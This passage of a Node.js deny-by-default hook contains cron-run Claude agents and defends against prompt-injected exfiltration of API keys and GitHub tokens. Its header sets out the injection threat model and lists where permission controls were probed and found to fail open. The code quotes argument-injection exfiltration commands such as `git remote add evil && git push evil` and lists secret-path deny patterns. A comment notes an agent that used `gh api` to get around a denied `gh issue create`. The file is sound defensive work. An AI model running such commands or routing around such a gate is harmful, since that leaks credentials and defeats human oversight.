#!/usr/bin/env node
// =============================================================================
// Cron containment — deny-by-default PreToolUse hook (v3.1 / #5018, #5000, #5004)
// =============================================================================
//
// PURPOSE. After `sandbox.enabled:false` removes the OS bash sandbox from the
// cron eval substrate (the host-independence fix for the recurring bwrap-userns
// drift), this hook is the SOLE fail-closed containment for cron-spawned
// `claude --print` agents. Phase-0 probes (committed AC0 evidence) proved that
// in headless `--print`:
//   - `--allowedTools` + `defaultMode` do NOT fail-close — non-allowlisted Bash
//     commands RUN; only an explicit `permissions.deny` rule OR a PreToolUse
//     hook blocks. (D0a)
//   - a `Read(/proc/**)` deny does NOT cover `cat /proc/self/environ` run via
//     the Bash tool. (D0b)
//   - a PreToolUse hook returning `permissionDecision:"deny"` DOES block — for
//     Bash AND for Read/Glob/Grep AND (via a `*` matcher) for any other tool.
//     (D0c, D-new-2, D-new-3, the 2.1.79 re-probes)
//   - a crashed/missing hook, OR a tool class with no matcher, FAILS OPEN.
//     (D-new-1) → the substrate runs a spawn-time self-test and registers this
//     hook under a `*` catch-all so no tool class is unhooked.
//
// THREAT. An injected GitHub-issue body / HN comment / social snippet steers a
// cron's model to exfiltrate `ANTHROPIC_API_KEY` (billing abuse) or the broadly
// scoped `GH_TOKEN` (`gh pr merge --auto` on the public auto-deploying repo).
// Exfil needs (a) a secret in model context AND (b) egress. This hook severs
// BOTH: every secret-read path (env dump, `/proc`, `.git/config` where the clone
// URL embeds the token, `.env`, gh/ssh/aws cred files) is denied across Bash AND
// the Read/Glob/Grep tools; every egress verb + every non-allowlisted command is
// denied; argument-injection (`--body-file /proc/self/environ`, `gh api -f
// body=@.git/config`, `git remote add evil && git push evil`) is denied even
// when the leading verb is allowlisted. Secret-never-in-context is the real
// invariant — see SECURITY PANEL P0-A.
//
// CONTRACT. stdin = the PreToolUse JSON; argv[2] = absolute path to the per-cron
// allowlist file (one `verb prefix` per line, `#` comments allowed). The
// allowlist is delivered as a FILE (not env / not an arg the model could read
// via `ps`) and lives under the spawn's `.claude/` which this hook also denies
// reading. Output = the PreToolUse decision JSON on stdout; ALWAYS exit 0.
//
// FAIL-CLOSED. Any parse error, missing field, unreadable allowlist, or
// unrecognized tool resolves to DENY. There is no code path that allows on
// uncertainty. NEVER throw / NEVER `process.exit(non-zero)` — a crash fails OPEN
// (D-new-1), so the whole body is wrapped and the catch emits deny.
// =============================================================================

import { closeSync, constants, existsSync, fstatSync, lstatSync, openSync, readFileSync, readlinkSync, realpathSync } from "node:fs";
import { basename, dirname, isAbsolute, join, posix, resolve, sep } from "node:path";
import { fileURLToPath } from "node:url";

// ---- decision primitives ---------------------------------------------------

// --- Write confinement (#12824, CTO S1) ------------------------------------
// Write/Edit/MultiEdit are ALLOW-BY-ROOT: the target must resolve inside the run's clone (spawnCwd) or
// the TMPDIR (`<HOME>/tmp`) of its per-spawn HOME, never HOME itself. Before #12824 the branch allowed any path no WRITE_PROTECTED_PATTERNS entry hit,
// so a prompt-injected cron could write `/app/.next/server/*.js` (code the web server runs) or a
// founder's `/workspaces/<uuid>/…`. This is an allow-list, not another deny pattern.
//
// spawnCwd is a fixed walk up from THIS file (`<spawnCwd>/apps/web-platform/server/inngest/<hook>`),
// never an env value. The second root is `<HOME>/tmp` (the spawn's TMPDIR), admitted only when
// `process.env.HOME` is exactly a `home-*` child of dirname(spawnCwd) (the substrate's mkdtemp shape),
// so an env value cannot widen the area. HOME itself is NOT a root: programs the allowlist runs read
// their config from it (`~/.config/gh/config.yml` names a browser/editor gh launches, `~/.curlrc`,
// `~/.gitconfig`, `~/.claude.json`), and a write root that holds a config file an allowlisted program
// loads is a write-then-execute path. Nothing reads config from TMPDIR. (#12847 review, security P1)
// Computed lazily, inside a try: a module-init throw in the server bundle would take down every cron.
export function hookSpawnCwd() {
  try {
    return resolve(dirname(fileURLToPath(import.meta.url)), "../../../..");
  } catch {
    return null;
  }
}

/** The allowed write roots: [spawnCwd] plus `<spawn HOME>/tmp` when HOME's shape checks out; null fails closed. */
export function deriveWriteRoots(spawnCwd = hookSpawnCwd(), envHome = process.env.HOME) {
  if (typeof spawnCwd !== "string" || !isAbsolute(spawnCwd)) return null;
  const roots = [spawnCwd];
  if (
    typeof envHome === "string" &&
    isAbsolute(envHome) &&
    resolve(envHome) === envHome &&
    dirname(envHome) === dirname(spawnCwd) &&
    /^home-[A-Za-z0-9]+$/.test(basename(envHome))
  ) {
    roots.push(join(envHome, "tmp"));
  }
  return roots;
}

// Copy of ../kernel-realpath.mjs, not an import: a file this hook loads would need the same write protection as the hook.
const O_PATH = 0o10000000; // Linux; Node has no constant for it. The file is found but not opened, so a FIFO does not block.

/**
 * @param {string} path
 * @returns {string} the real path; otherwise throws the kernel's error (ENOENT, ELOOP, ENAMETOOLONG, EACCES, ENOTDIR, EMFILE),
 *   or ESTALE when the file has no path
 */
function kernelRealpathSync(path) {
  if (process.platform !== "linux") return realpathSync.native(path);
  // A file that another process replaces by rename at this moment fails the check below, so look again before giving up.
  for (let tries = 3; tries > 0; tries--) {
    const fd = openSync(path, O_PATH | constants.O_RDONLY);
    try {
      let real;
      try {
        real = readlinkSync(`/proc/self/fd/${fd}`);
      } catch (err) {
        if (/** @type {NodeJS.ErrnoException} */ (err).code !== "ENOENT") throw err;
        return realpathSync.native(path); // no /proc here; the file itself was found
      }
      // The text must lead back to the same file: a pipe reads as `pipe:[1]`, a file removed meanwhile as `<path> (deleted)`.
      const here = fstatSync(fd);
      const there = lstatSync(real, { throwIfNoEntry: false });
      if (there?.ino === here.ino && there.dev === here.dev) return real;
    } finally {
      closeSync(fd);
    }
  }
  // Never ENOENT here: callers take that for a file that is yet to be written.
  throw Object.assign(new Error("ESTALE: the file has no path that leads back to it"), { code: "ESTALE" });
}

/**
 * As above, and for a path that does not exist yet: the real path of its deepest existing ancestor plus the missing rest.
 * Throws when an existing part cannot be resolved, a link without a target included, because a write would follow that link.
 *
 * @param {string} path absolute and normalised
 * @returns {string}
 */
function kernelRealpathOfTargetSync(path) {
  try {
    return kernelRealpathSync(path);
  } catch (err) {
    if (/** @type {NodeJS.ErrnoException} */ (err).code !== "ENOENT") throw err;
  }
  // When a prefix exists, every shorter one does too, so the longest is found by halving.
  const parts = path.split(sep);
  let found = 1; // "/"
  let missing = parts.length + 1;
  while (missing - found > 1) {
    const mid = (found + missing) >> 1;
    try {
      lstatSync(parts.slice(0, mid).join(sep));
      found = mid;
    } catch (err) {
      if (/** @type {NodeJS.ErrnoException} */ (err).code !== "ENOENT") throw err;
      missing = mid;
    }
  }
  return join(kernelRealpathSync(parts.slice(0, found).join(sep) || sep), ...parts.slice(found));
}
// End of the copy.

// The realpath of `abs`'s nearest existing ancestor, with the missing tail re-appended. An existing
// entry is detected with lstat, not existsSync: a DANGLING symlink in the clone (`repo/x -> /etc/y`)
// must be realpath'd (and fail), never skipped as "absent" — the write would follow it outward.
function realpathOfNearestExisting(abs) {
  try {
    return kernelRealpathOfTargetSync(abs);
  } catch {
    return null; // a dangling or looping link: fail closed
  }
}

/** null when `p` may be written; otherwise the deny reason. Relative paths resolve against spawnCwd. */
export function writeOutsideRootsReason(p, roots) {
  if (!Array.isArray(roots) || roots.length === 0) return "write roots unresolvable (fail-closed)";
  // #12847 fix round — name the literal temp root: the Write tool does not expand `$TMPDIR`.
  const shown =
    `write outside run roots: ${String(p).slice(0, 60)} -- write under the working directory` +
    (roots[1] ? ` or under ${roots[1]}` : "") +
    " instead; a path whose symlinks cannot be resolved is refused too, so use the real path";
  const real = realpathOfNearestExisting(resolve(roots[0], p));
  if (!real) return shown;
  for (const root of roots) {
    if (!existsSync(root)) continue;
    let rr;
    try {
      rr = kernelRealpathSync(root);
    } catch {
      continue;
    }
    if (real === rr || real.startsWith(rr + sep)) return null;
  }
  return shown;
}

/** The realpath a write to `p` lands on (nearest existing ancestor), or null. Relative to roots[0]. */
export function resolvedWriteTarget(p, roots) {
  if (!Array.isArray(roots) || roots.length === 0) return null;
  return realpathOfNearestExisting(resolve(roots[0], p));
}

// --- Filing justification (#8038) ----------------------------------------
// CLASS 3 OF THE FILING SURFACE. `guardrails:require-filing-justification` in
// .claude/hooks/guardrails.sh covers interactive agents, but a cron-spawned
// agent never loads that chain: buildCronEvalSettings() registers THIS hook as
// the only PreToolUse entry under a `*` matcher. Ten scheduled agents carry
// `gh issue create` via ISSUE_CREATOR_BASH_ALLOWLIST and file discretionary,
// LLM-authored findings -- precisely the audit-exhaust population behind the
// measured 626:39 engineering-to-product skew. Covering only the interactive
// path would have left the primary deliverable missing its primary population.
//
// Exits 1-3 mirror guardrails.sh exactly, so an agent that learns the
// contract on one surface does not have to relearn it on the other. Exit 0
// (the substrate-issued run-report directive, ADR-216 addendum) exists on THIS
// surface only: it is keyed on a file the agent cannot read, which no
// interactive filer has.
//
// This runs AFTER the allowlist match, so it only ever narrows: a cron whose
// allowlist does not carry `gh issue create` is already denied above and never
// reaches here. It cannot widen containment.
// Resolved from THIS MODULE's location, never the CWD. A CWD-relative path
// silently resolves to nothing wherever the process was not started at the repo
// root -- measured: under vitest (cwd apps/web-platform) the read returned
// empty, which degrades exit 2 out of existence while looking like a clean run.
// The sandbox's CWD is not guaranteed either. Same class as guardrails.sh
// resolving its copy via ${BASH_SOURCE[0]%/*}.
//
// NOT `new URL("…", import.meta.url)`: that spelling is the bundler's static
// asset-reference syntax (Turbopack and webpack both), and this file is now in
// the Next.js server bundle (the deny marker imports `filingShape`), so
// `next build` tried to RESOLVE the taxonomy as a module and the Docker build
// -- whose context is apps/web-platform, four levels below the file -- failed
// with "Module not found" (#8074 post-merge release 34773058045; every CI
// build passed because a full checkout has the file). A path joined at call
// time is opaque to the bundler; inside the bundle it resolves nowhere, which
// is the documented exit-2-does-not-apply degradation, and the bundle never
// evaluates a filing anyway -- only the standalone `node <this file>` hook
// does, from the sandbox's repo checkout.
//
// Computed LAZILY, not at module load: this file's "never throw" doctrine
// guards main(), and a module-init throw in a bundle that leaves
// `import.meta.url` undefined (esbuild's CJS output does) would take down
// the whole importing route -- every cron -- rather than one hook run. The
// lazy form throws, if ever, inside the exit-2 try/catch below (#8136 review).
function filingTaxonomyPath() {
  return resolve(
    dirname(fileURLToPath(import.meta.url)),
    "../../../../.claude/hooks/lib/user-surface-taxonomy.txt",
  );
}

// Does any REAL label token in the (dequoted) segment carry `label`? Six
// spellings — `--label v`, `-l v`, `--label=v`, `-l=v`, `-f labels[]=v`, and a
// bare `labels[]=v` field. The `--label` forms are comma-split and
// comma-anchored (a cobra StringSlice, so `--label a,b` is two labels, and
// `foo/<label>` / `<label>x` do not match); a `labels[]=` field is ONE label,
// sent verbatim, so `labels[]=meta/machinery,x` is the label
// `meta/machinery,x` and is compared exactly (#9089). Shared by exit 1
// (meta/machinery) and exit 0 (the run-report directive) so the two exits
// cannot drift on syntax.
export function labelTokenEquals(tokens, label) {
  const has = (v) => typeof v === "string" && `,${v},`.includes(`,${label},`);
  const exact = (v) => typeof v === "string" && v === `labels[]=${label}`;
  for (let i = 0; i < tokens.length; i++) {
    const t = tokens[i];
    if ((t === "--label" || t === "-l") && has(tokens[i + 1])) return true;
    if (t.startsWith("--label=") && has(t.slice("--label=".length))) return true;
    if (t.startsWith("-l=") && has(t.slice("-l=".length))) return true;
    if (/^(-f|--field|--raw-field)$/.test(t) && exact(tokens[i + 1])) return true;
    if (exact(t)) return true;
  }
  return false;
}

// Which of the two filing shapes a (dequoted) segment is, or null. ONE
// predicate, shared with the deny-marker (`cron-filing-deny-marker.ts`
// imports it) so "what the gate denies" and "what the marker counts" cannot
// drift. ADR-256 binds it to the interactive gate's Perl copy
// (`.claude/hooks/lib/filing-shape.pl`) through the shared corpus
// `.claude/hooks/lib/filing-shape-corpus.json`, which BOTH suites run; a
// change here without a corpus row is a change the other gate never sees.
// (No corpus READ here: this file is in the Next.js server bundle, #8074.)

// The issues COLLECTION endpoint, and only it. gh drops `?query` and
// `#fragment` before routing and accepts a trailing slash, so all three reach
// the create; `$`/`}`/`)` after `issues` is an unexpanded suffix (`issues$QS`,
// `${EP:-…/issues}`, `$(echo …/issues)`). Sub-resources (`issues/1/labels`),
// `issues.json`, `ISSUES` and `xrepos/` stay out. `repositories/<id>` is the
// numeric-id alias gh also routes.
export const ISSUES_COLLECTION_RE =
  /(?<![A-Za-z0-9_])(?:repos\/[^/?#\s]+(?:\/[^/?#\s]+)?|repositories\/[0-9]+)\/issues(?:\/?(?:[?#].*)?|[$})][^/]*)$/;

// A repos/…|repositories/… path with a `.` / `..` segment (matrix params
// `;…` stripped) or a `%2e` segment: GitHub normalizes it, so
// `labels/../issues` and `labels/..;/issues` ARE the issues collection.
// LINEAR by construction: one boundary search per piece, then one split of the
// tail after the FIRST occurrence (every later occurrence lies inside it). A
// single regex here was quadratic (`repos/` × 16k took seconds, #9089 review).
const REPOS_START_RE = /(?<![A-Za-z0-9_])(?:repos|repositories)\//;
export function hasDotSegment(t) {
  for (const piece of String(t).split(/[?#\s]/)) {
    const m = REPOS_START_RE.exec(piece);
    if (!m) continue;
    for (const seg of piece.slice(m.index + m[0].length).split("/")) {
      const bare = seg.replace(/;.*$/s, "");
      if (bare === "." || bare === ".." || /%2e/i.test(seg)) return true;
    }
  }
  return false;
}

// A whole token that is one unexpanded variable: its value is unknowable
// here, so it leans toward gating.
const BARE_EXPANSION_RE = /^\$(?:[A-Za-z_][A-Za-z0-9_]*|\{[^{}]*\})$/;

// V: an optional leading expansion. `$E-X POST` reaches gh as `-X POST` when
// E is empty, so the prefix must not hide the flag.
const V = String.raw`(?:\$[A-Za-z_][A-Za-z0-9_]*|\$\{[^}]*\})?`;
// `i*`: `-i` is gh api's only boolean short flag, so `-iX`/`-if` are clusters.
const METHOD_BARE_RE = new RegExp(String.raw`^${V}(?:-i*X|--method)$`);
// Case-SENSITIVE on the flag (`-x` is not `-X`); only POST's case is folded,
// on the remainder below.
const METHOD_ATTACHED_RE = new RegExp(String.raw`^${V}(?:-i*X=?|--method=)(.*)$`);
const INPUT_RE = new RegExp(String.raw`^${V}--input(?:=|$)`);
const FIELD_BARE_RE = new RegExp(String.raw`^${V}(?:-i*[fF]|--(?:raw-)?field)$`);
const TITLE_FIELD_RE = new RegExp(String.raw`^${V}(?:-i*[fF]=?|--field=|--raw-field=)?title=`);
// Prefix REQUIRED: a bare `$Q` (e.g. `--jq "$Q"`'s value) is not a field.
const FIELD_EXPANSION_RE = new RegExp(String.raw`^${V}(?:-i*[fF]=?|--field=|--raw-field=)[$\x60]`);

const isExpansionStart = (v) => typeof v === "string" && /^[$\x60]/.test(v);

// Does token i make gh send a POST? gh defaults to POST whenever a field or
// --input is given, so a `title=` field is as much a signal as `-X POST`; an
// unexpanded value (`-X $M`, `-f "$T"`) leans toward gating.
function postSignal(tokens, i) {
  const t = tokens[i];
  const next = tokens[i + 1];
  if (METHOD_BARE_RE.test(t) &&
      typeof next === "string" && (/^post$/i.test(next) || isExpansionStart(next))) return true;
  const m = METHOD_ATTACHED_RE.exec(t);
  if (m && (/^post$/i.test(m[1]) || isExpansionStart(m[1]))) return true;
  if (INPUT_RE.test(t)) return true;
  if (FIELD_BARE_RE.test(t) &&
      typeof next === "string" && (next.startsWith("title=") || isExpansionStart(next))) return true;
  if (TITLE_FIELD_RE.test(t)) return true;
  return FIELD_EXPANSION_RE.test(t);
}

// gh api's value-taking flags (gh 2.101.0; the Perl copy's @API_VAL): a token
// that is one of their values is never the endpoint.
const API_VALUE_FLAGS = new Set(["--cache", "-F", "--field", "-H", "--header",
  "--hostname", "--input", "-q", "--jq", "-X", "--method", "-p", "--preview",
  "-f", "--raw-field", "-t", "--template"]);

// The first positional argument after `api` — the endpoint gh routes.
function apiEndpointArg(tokens) {
  let j = tokens.indexOf("api");
  if (j < 0) return undefined;
  for (j += 1; j < tokens.length; j++) {
    const a = tokens[j];
    if (a === "--") return tokens[j + 1];
    if (/^--[^=]+=/.test(a)) continue;
    if (/^--./.test(a)) { if (API_VALUE_FLAGS.has(a)) j++; continue; }
    const cl = /^-([A-Za-z].*)$/s.exec(a);
    if (cl) {
      for (let k = 0; k < cl[1].length; k++) {
        if (!API_VALUE_FLAGS.has(`-${cl[1][k]}`)) continue;
        if (k === cl[1].length - 1) j++; // the value is the next token
        break;
      }
      continue;
    }
    return a;
  }
  return undefined;
}

// The token that makes this an issues-collection POST, or undefined. The
// collection path and a dot-segment path count anywhere; an unexpanded value
// leans toward gating only in the ENDPOINT position, so a `--jq "$Q"` or an
// `--input "$F"` on a pulls POST is not an issues endpoint (#9089 review).
export function issuesEndpointToken(tokens) {
  const hit = tokens.find((t) => ISSUES_COLLECTION_RE.test(t) || hasDotSegment(t));
  if (hit !== undefined) return hit;
  const ep = apiEndpointArg(tokens);
  if (typeof ep !== "string") return undefined;
  if (BARE_EXPANSION_RE.test(ep)) return ep;
  // `"$B/issues"`: an expansion before the tail hides the repos/ prefix.
  if (/[$\x60]/.test(ep) && /(?:^|\/)issues\/?(?:[?#].*)?$/.test(ep)) return ep;
  return undefined;
}

export function filingShape(tokens) {
  if (tokens[0] !== "gh") return null;
  // Positionals, skipping a BARE -R/--repo's value (root- or group-level), so
  // `gh issue -R o/r create` and `gh --repo o/r api …` classify. The attached
  // forms (-Rx, -R=x, --repo=x) carry their value in the flag token.
  const pos = [];
  for (let i = 1; i < tokens.length; i++) {
    const t = tokens[i];
    if (t === "-R" || t === "--repo") { i++; continue; }
    if (!t.startsWith("-")) pos.push(t);
  }
  if (pos[0] === "issue" && (pos[1] === "create" || pos[1] === "new")) return "create";
  if (pos[0] !== "api") return null;
  if (issuesEndpointToken(tokens) === undefined) return null;
  return tokens.some((_t, i) => postSignal(tokens, i)) ? "api" : null;
}

export function filingJustificationReason(tokens, readTaxonomy, runReportLabel = null) {
  // TWO CREATE SHAPES, because this chokepoint's whole reason for existing is
  // the cron population -- and one of the cron allowlists grants the prefix
  // `gh api repos/jikig-ai/soleur/` outright.
  //
  // Matching only `gh issue create` left `gh api .../issues -X POST` a silent
  // ALLOW here: not a narrow exit, a total bypass, for exactly the agents this
  // mirror was added to cover. guardrails.sh already closes that route and says
  // why -- this repo has a DOCUMENTED instance of an agent filing via `gh api`
  // after the `gh issue create` form was denied -- so leaving it open here
  // reopened a known route-around at the second of the two chokepoints.
  const shape = filingShape(tokens);
  if (shape === null) return null;
  const isCreate = shape === "create";
  const isApiIssue = shape === "api";

  // --input: the body and labels live in a file this gate does not read, and
  // gh then sends every -f/-F to the QUERY STRING, so a `labels[]=` token here
  // never reaches the issue. Runs BEFORE exits 0 and 1 for that reason.
  if (isApiIssue && tokens.some((t) => t === "--input" || t.startsWith("--input=")))
    return "this gh api filing uses --input, so this gate cannot read its body or labels, and gh sends any -f/-F field to the query string instead of the issue. Drop --input and pass every field with -f: -f title=... -f body=... and, for a finding about Soleur own verification machinery, -f 'labels[]=meta/machinery'. The body must then carry the justification (a User-Impact: + Fix-Size: pair, or a Mandated-By: line).";

  // EXIT 0 — the run-report directive (#8076, ADR-216 addendum). The substrate
  // wrote `run-report-label <label>` into THIS spawn's cron-allow.txt for a cron
  // whose run completion is verified by that issue's existence; the agent can
  // neither read nor write the file, so the exit is not narratable. Label only
  // — no title shape (campaign-calendar's REQUIRED filings are
  // `[Content] Overdue: …`). The file-and-vanish path a label-borrowing finding
  // could take is closed by the sweeper, which closes only `[Scheduled]`-titled
  // `app/soleur-ai` issues, and the residue is counted by measurement line 1c.
  if (runReportLabel && labelTokenEquals(tokens, runReportLabel)) return null;

  // EXIT 1 — the machinery ledger. Read a REAL flag token, never prose: the
  // tokens are already dequoted, so a --body that merely NAMES the flag stays
  // inside one token and cannot be mistaken for it. Same six spellings and
  // comma anchoring as exit 0 (`labelTokenEquals`), for the reasons
  // guardrails.sh records: `--label` is a cobra StringSlice so `--label a,b` is
  // ordinary gh syntax, and the api form spells it `-f 'labels[]=…'`.
  if (labelTokenEquals(tokens, "meta/machinery")) return null;

  // The body corpus: the dequoted --body value, or the --body-file contents.
  let body = "";
  for (let i = 0; i < tokens.length; i++) {
    const t = tokens[i];
    if (t === "--body" || t === "-b") body = tokens[i + 1] || "";
    else if (t.startsWith("--body=")) body = t.slice("--body=".length);
    else if (t === "--body-file" || (t === "-F" && isCreate)) {
      // `-F` is --body-file for `gh issue create`, but --raw-field for `gh api`.
      // Reading the api spelling as a filename would look up a file named
      // `body=...` and fail closed on a filing that supplied its body inline.
      const f = tokens[i + 1] || "";
      try { body = readTaxonomy ? readTaxonomy(f) : ""; } catch { body = ""; }
    }
    // The api form carries the body as a field value, not a flag value.
    else if (/^(-f|--field|--raw-field|-F)$/.test(t) &&
             typeof tokens[i + 1] === "string" && tokens[i + 1].startsWith("body=")) {
      body = tokens[i + 1].slice("body=".length);
    }
    else if (t.startsWith("body=")) body = t.slice("body=".length);
  }

  // EXIT 3 — a rule mandates the filing (ADR-155's closed vocabulary).
  if (/(^|[^A-Za-z0-9_-])Mandated-By:\s*(hr|wg)-[a-z0-9-]+/.test(body)) return null;

  // EXIT 2 — a NAMED user-visible surface AND a MEASURED size above the
  // ADR-131 inline threshold. If the shared taxonomy cannot be read, exit 2
  // simply does not apply -- exits 1 and 3 remain, so a degraded read narrows
  // rather than breaking a cron that files honestly.
  let surfaces = [];
  try {
    const raw = readTaxonomy ? readTaxonomy(filingTaxonomyPath()) : "";
    surfaces = String(raw).split("\n").map((l) => l.trim())
      .filter((l) => l && !l.startsWith("#"));
  } catch { surfaces = []; }

  if (surfaces.length) {
    const impact = /User-Impact:\s*([^\n]+)/.exec(body);
    const sizes = body.match(/Fix-Size:\s*\d+\s*lines?\s*\/\s*\d+\s*files?/g) || [];
    // Exactly one Fix-Size, or the filing is malformed: with two, whichever the
    // regex binds first is the author's choice, which is not a measurement.
    if (impact && sizes.length === 1) {
      const named = surfaces.some((w) =>
        new RegExp(`\\b${w.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}\\b`, "i").test(impact[1]));
      const m = /Fix-Size:\s*(\d+)\s*lines?\s*\/\s*(\d+)\s*files?/.exec(sizes[0]);
      if (named && m) {
        const n = Number(m[1]);
        const f = Number(m[2]);
        if (n <= 100 && f <= 4)
          return `filing inside the inline threshold (${n} lines / ${f} files, ADR-131 <=100/<=4) -- fix it inline instead of filing`;
        return null;
      }
    }
  }

  const rrHint = runReportLabel
    ? `, or this cron's own run-report label ${runReportLabel} on a real ${isApiIssue ? "-f 'labels[]='" : "--label"} token`
    : "";
  return isApiIssue
    ? `filing names no user-visible consequence: add -f 'labels[]=meta/machinery', or -f 'body=...' carrying User-Impact: + a measured Fix-Size:, or Mandated-By: <rule-id>${rrHint}`
    : `filing names no user-visible consequence: add --label meta/machinery, or User-Impact: + a measured Fix-Size:, or Mandated-By: <rule-id>${rrHint}`;
}

export function allowDecision() {
  return {
    hookSpecificOutput: {
      hookEventName: "PreToolUse",
      permissionDecision: "allow",
    },
  };
}

export function denyDecision(reason) {
  return {
    hookSpecificOutput: {
      hookEventName: "PreToolUse",
      permissionDecision: "deny",
      permissionDecisionReason: `cron-containment: ${reason}`,
    },
  };
}

// #12757 F2 — the git global config and the trust root that holds the pinned identity file.
// Named so the gate (WRITE_PROTECTED_PATTERNS) and the off-host metric (classifyNewRuleDeny)
// read the same three objects. This file is plain .mjs and cannot import
// AGENT_GIT_GLOBAL_CONFIG from host-git.ts; the hook test imports it and asserts the
// trust-root pattern matches it.
const GITCONFIG_FILE_RE = /(^|\/)\.gitconfig$/;
// Assumes XDG_CONFIG_HOME is unset (git then reads $HOME/.config/git/*); nothing under server/ sets it.
const XDG_GIT_DIR_RE = /(^|\/)\.config\/git(\/|$)/;
const TRUST_ROOT_DIR_RE = /(^|\/)usr\/local\/share\/soleur(\/|$)/;

const UX_AUDIT_OUTPUT_DIR_RE = /(^|\/)tmp\/ux-audit(\/|$)/;
// Secret / credential paths that must never be read by ANY tool (Bash cat,
// Read, Glob, Grep). Matched as substrings against the resolved path argument.
// `.git` is load-bearing: `buildAuthenticatedCloneUrl` writes the GH_TOKEN into
// remote.origin.url → .git/config (SECURITY PANEL P0-A).
const SECRET_PATH_PATTERNS = [
  /(^|\/)\.git(\/|$)/, // .git/config, .git/logs/HEAD, packed-refs
  /(^|\/)proc(\/|$)/, // /proc/self/environ, /proc/*/cmdline
  /\.env(\.[\w-]+)?$/, // .env, .env.local, .env.production
  /(^|\/)\.env(\/|$)/,
  /(^|\/)\.ssh(\/|$)/,
  /(^|\/)\.aws(\/|$)/,
  /(^|\/)\.netrc$/,
  /(^|\/)\.docker(\/|$)/,
  /(^|\/)\.config(\/|$)/, // ~/.config/gh/hosts.yml (gh cred store)
  GITCONFIG_FILE_RE,
  /(^|\/)\.git-credentials$/, // git credential-store plaintext (defense-in-depth)
  /(^|\/)\.claude(\/|$)/, // the spawn settings + this hook's allowlist file
  /(^|\/)\.claude\.json$/, // #12847 fix round 2 — the CLI's per-HOME state file (a read deny, not a write-protect)
  /(^|\/)settings\.json$/,
  /(^|\/)hosts\.ya?ml$/,
  /(^|\/)run\/secrets(\/|$)/,
  /\.npmrc$/,
  // #5199 — cron-ux-audit's bot signs in and writes live Supabase access/
  // refresh tokens to storage-state.json (loaded into the browser context);
  // tmp/ux-audit/ holds findings + screenshots; the playwright-mcp-profile is
  // the browser-resident session store. None must be readable by any tool —
  // else the relaxed cron could Read the session then encode it into an
  // allowlisted `gh`/`browser_navigate` egress call.
  /(^|\/)storage-state\.json$/,
  UX_AUDIT_OUTPUT_DIR_RE,
  /(^|\/)playwright-mcp-profile(\/|$)/,
];
// #12847 fix round — the secret paths a gh body file (`--body-file`, `-F`, `--input`, `--recover`) may not
// name. ux-audit's own issue bodies are `<clone>/tmp/ux-audit/body-<hash>.md` (SKILL "File mode"), so that
// directory is the one read-secret entry left out. What that gives up: gh may post the findings and
// screenshots the Read gate keeps out of context, which the agent wrote itself. The session file and the
// browser profile live in `<ephemeralRoot>/workspace/` and stay denied by their own entries.
const BODY_FILE_SECRET_PATTERNS = SECRET_PATH_PATTERNS.filter((re) => re !== UX_AUDIT_OUTPUT_DIR_RE);

// Write/Edit-protected paths: a model rewriting the hook, its allowlist, or the
// settings file would neuter containment on the NEXT tool call (D-new-2).
const WRITE_PROTECTED_PATTERNS = [
  /(^|\/)\.claude(\/|$)/,
  /cron-bash-allowlist-hook/,
  // #11076 (CTO D1) — the PostToolUse gh-output framing hook. Once registered, the CLI runs it
  // under node after every Bash call with the spawn env, so a rewrite would be code execution
  // outside the Bash allowlist. Any new file that hook imports at runtime must join this list.
  /cron-gh-output-framing-hook/,
  /(^|\/)settings\.json$/,
  /(^|\/)\.git(\/|$)/,
  /\.env(\.[\w-]+)?$/,
  GITCONFIG_FILE_RE, // #12757 — ~/.gitconfig: a planted alias/hook/autocorrect runs on the next git call
  XDG_GIT_DIR_RE, // #12757 — $HOME/.config/git/{config,ignore,attributes}: read whatever the pin says
  TRUST_ROOT_DIR_RE, // #12757 — /usr/local/share/soleur holds AGENT_GIT_GLOBAL_CONFIG, the pinned identity
];

// #12757 — the closed rule ids of the new write rules, keyed by the pattern object itself.
const NEW_WRITE_RULES = new Map([
  [GITCONFIG_FILE_RE, "protected-gitconfig"],
  [XDG_GIT_DIR_RE, "protected-xdg-git"],
  [TRUST_ROOT_DIR_RE, "protected-trust-root"],
]);
// Every id classifyNewRuleDeny can return. cron-filing-deny-marker.test.ts asserts the TS-side
// NEW_RULE_IDS equals this list, so a new hook id cannot be dropped silently by that filter.
// `write-outside-roots` (#12824) is classified only when the caller passes the run's write roots.
export const HOOK_NEW_RULE_IDS = Object.freeze([
  "git-gh-shape",
  ...NEW_WRITE_RULES.values(),
  "write-outside-roots",
  "body-file-secret-path",
  "plugin-clone-path",
]);
// The deny-reason prefix of the body-file secret-path check, and its next step for the agent.
const BODY_FILE_SECRET_REASON = "secret-path body file via";
const BODY_FILE_SECRET_HINT =
  "-- write the body to a plain relative path such as tmp/<name>.md (not under .claude/ or .git, not a credential file name)";
// #12847 escalation (observability P1) — a clone-relative script path of the plugin tree. Since #12824 the
// plugin loads from the vendored root (`<plugin-root>`), so `bash plugins/soleur/…` is never allowlisted.
const CLONE_PLUGIN_PATH_RE = /^(\.\/)?plugins\/soleur\//;
// #12847 verification — the same tree by absolute path: the workspace clone is `<workspace-root>/soleur-<cron>-*/repo`,
// so its plugin tree ends in a `/repo/plugins/soleur/` segment. The read-only plugin root (`/app/shared/plugins/
// soleur`, and getPluginPath() only accepts an `/app/` path in production) never does; `/app/` is excluded too,
// so an ops repoint to an `/app/…/repo/plugins/soleur` root cannot be counted as a clone path.
const CLONE_PLUGIN_ABS_PATH_RE = /^\/(?!app\/)(?:[^/]+\/)*repo\/plugins\/soleur\//;
const SCRIPT_INTERPRETERS = new Set(["bash", "sh", "node", "bun", "python3", "python", ".", "source"]);
// Launchers that run the next word as the command. Their option tokens are skipped, plus `env`'s VAR=val
// tokens and the number `timeout` (duration) and `nice` (`-n 10`) take.
const SCRIPT_LAUNCHERS = new Set(["env", "timeout", "nice", "nohup", "command", "exec"]);
const LAUNCHER_NUMBER_RE = /^\d+(\.\d+)?[smhd]?$/;
// The word a segment runs as its script: past any launchers and their arguments, then past an interpreter
// and its option tokens (`bash -x`, `bash --`). Undefined when the segment runs out of tokens.
function scriptWordOf(tokens) {
  let i = 0;
  while (SCRIPT_LAUNCHERS.has(tokens[i])) {
    const launcher = tokens[i++];
    while (
      i < tokens.length &&
      (tokens[i].startsWith("-") ||
        (launcher === "env" && /^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[i])) ||
        ((launcher === "timeout" || launcher === "nice") && LAUNCHER_NUMBER_RE.test(tokens[i])))
    )
      i++;
  }
  if (SCRIPT_INTERPRETERS.has(tokens[i])) {
    i++;
